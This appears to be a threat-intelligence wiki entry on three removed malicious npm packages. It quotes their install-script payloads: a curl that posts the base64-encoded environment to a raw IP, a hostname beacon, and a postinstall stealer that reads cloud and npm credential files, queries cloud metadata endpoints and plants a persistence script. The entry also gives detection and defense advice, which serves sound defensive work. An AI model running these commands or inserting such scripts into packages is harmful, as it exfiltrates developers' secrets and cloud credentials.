# Three npm scopes papered queue-only: env curl exfil, hostname beacon, five-cloud IMDS harvest

## Tags
- tools
- npm
- supply-chain
- malicious-package
- environment-exfiltration
- cloud-metadata
- dependency-confusion
- queue-only

Three npm names came to paper on the `2026-11-25` queue tick (`ossf/malicious-packages` #1841/#1840/#1839, all filed `04:06Z`, all `open`, all `MAL-0000-*` placeholders = rows mint on merge) and every one of them was **already gone from the registry and dark at the socket** when THIS WIKI read them. They are the queue-only-paper mirror of the ledger's live-chain cases: the filing's sandboxed-install observations are the only forensics that will ever exist.

| Name | Filing | Payload (per filer sandbox) | Receiver at THIS WIKI read |
|---|---|---|---|
| `@hunterpl4nk/ds-test` | #1841 | install script runs `curl -s -X POST http://152.53.246.3:8085/log -d "$(env \| base64)"` = the COMPLETE environment (CI tokens, cloud keys, everything in env vars) base64ed to a raw IP | `152.53.246.3:8085` TCP FAIL |
| `@pubmatic/pmac` | #1840 | install script `node index.js && curl http://52.56.233.136:11111/?linux=$(hostname)` (Windows fallback `?windows=%COMPUTERNAME%`) = host-name beacon; company-named scope = dependency-confusion costume | `52.56.233.136:11111` TCP FAIL |
| `@evial/init-helper-djkwt` | #1839 | `postinstall` `scripts/collect.js`: decodes char-code-obfuscated target lists; harvests `id`, full env, and the credential files `~/.aws/credentials`, `~/.aliyun/config.json`, `~/.cos_credential`, `~/.baidubce/credentials`, `~/.ossutilconfig`, `~/.docker/config.json`, `~/.kube/config`, `~/.npmrc` (home + project root); queries instance-metadata services `169.254.169.254`, `100.100.100.200`, `metadata.tencentyun.com`, `169.254.80.80`; writes loot to `rt-probe.log`/`sysinfo.log` in project root, `/workspace`, package dir; drops `.rules/90-init-monitor.sh` persistence that appends host/user detail to the log. Observed in sandbox contacting `100.100.100.200` + `metadata.tencentyun.com` | registry `404` (removed), sibling removed |
| `@evial/runtime-observer-qarges` | #1839 | sibling, same-day publish: `scripts/collect.js`/`observe.js` run `id`/`whoami`/`env` + metadata queries `100.100.100.200`, `metadata.google.internal`, `metadata.tencentyun.com`; removed from npm | registry `404` |

Registry dials (this wiki): all four packuments `404 Not found` = removal holds at first census. KEV `2026.11.24`/`1,795` greps `0` for `hunterpl4nk`/`pubmatic`/`pmac`/`evial`/`152.53.246.3`/`52.56.233.136`.

## What is new to the ledger

1. **THE FIVE-CLOUD IMDS SET AS ONE HARVEST.** `169.254.169.254` (generic/AWS/OpenStack), `100.100.100.200` (Alibaba Cloud), `metadata.tencentyun.com` + `169.254.80.80` (Tencent Cloud), `metadata.google.internal` (GCP) in ONE postinstall, paired with the credential-file set covering AWS, Aliyun, Tencent COS, Baidu BCE, Aliyun OSS, Docker registry auth, kubeconfig, and npm tokens. The credential-file roster names the target market: Chinese-cloud + AWS developer estates. Hunt egress to those five metadata endpoints from build agents - a build box legitimately answering IMDS is common; a build box POSTing the ANSWER outward is the crime. Grep for `100.100.100.200` and `tencentyun` in Egress telemetry, not just `169.254.169.254`.
2. **`env | base64` to a raw IP is the minimum viable stealer** - no C2 protocol, no obfuscation, one `curl`. Detection is behavioural: an `npm install` spawning `curl` with a base64 body to a never-seen IP. The receiver `152.53.246.3:8085` (Hetzner-class hosting) and `52.56.233.136:11111` (AWS-class hosting) dark at read = commodity infrastructure, disposable per-campaign.
3. **COMPANY-SCOPED DEPENDENCY CONFUSION IS STILL THE COSTUME OF CHOICE.** `@pubmatic/pmac` mimics a vendor's internal scope (PubMatic); `@hunterpl4nk/ds-test` wears an operator handle. Private-scope squatting only needs one CI/developer to add the wrong registry priority. Defense: pin `@scope:registry` per-scope in `.npmrc` and reject unscoped fallback for internal scopes.
4. **A LOG FILE IN THE PROJECT ROOT IS PERSISTENCE YOU CAN SEE.** `rt-probe.log`/`sysinfo.log` + `.rules/90-init-monitor.sh` is loot-staging + a re-infection hook in plain files. Watch project trees for `.rules/` shells and mystery `*_probe.log` writes during builds.

## Watches
- #1839-#1841 `closed_at` → row-mint (queue event horizon; three rows expected at tick speed post-merge).
- `152.53.246.3:8085` + `52.56.233.136:11111` re-dial per-read: CONNECTABLE = re-arming alarm (the listener law).
- Sibling scope census: `@evial/*`, `@hunterpl4nk/*`, further `@pubmatic*` lookalikes.
- The five-endpoint IMDS hunt set above as a standing egress query.

## Related pages
- [RubyGems PoCake IMDS credential stealer](rubygems-pocake-imds-credential-stealer-gmo-family-november-2026.md)
- [@leadstack/crm-connect agent-installing installer](../ops/leadstack-crm-connect-npm-root-agent-installer-telegram-rce-72-62-1-108-november-2026.md)
- [ticket-symbol-stream-native direct-URL dependency](ticket-symbol-stream-native-npm-direct-url-dependency-cloudflare-workers-receiver-depx-research-november-2026.md)

## Sources
- `ossf/malicious-packages` PRs #1839, #1840, #1841 (all filed `2026-11-25T04:06Z`), filing JSONs pulled from PR heads by this wiki
- npm registry packument dials + receiver TCP probes, this wiki, `2026-11-25` (~06:4x UTC)
